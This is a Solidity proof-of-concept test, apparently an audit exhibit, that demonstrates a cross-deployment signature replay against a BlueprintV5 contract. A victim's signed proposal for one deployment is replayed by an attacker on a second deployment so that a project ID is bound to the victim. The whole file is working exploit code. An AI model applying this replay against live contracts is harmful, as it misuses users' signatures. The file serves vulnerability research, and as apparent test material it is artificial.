// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../src/BlueprintV5.sol";

contract Exploit_105_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 pk = 0xB0B;
        address victim = vm.addr(pk);
        address attacker = address(0xA77AC);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        BlueprintV5 blueprint2 = new BlueprintV5();
        blueprint2.initialize();
        _protocol(address(blueprint2));

        bytes32 projectIdA = bytes32(uint256(0x1111));
        bytes32 projectIdB = bytes32(uint256(0x2222));
        string memory rec = "base64RecParam";
        string memory url = "https://server";

        bytes32 digest = blueprint.getRequestProposalDigest(projectIdA, rec, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(attacker);
        blueprint2.createProjectIDAndProposalRequestWithSig(projectIdB, rec, url, sig);

        assertEq(
            blueprint2.getLatestUserProjectID(victim),
            projectIdB,
            "cross-deployment replay did not bind victim"
        );
    }
}
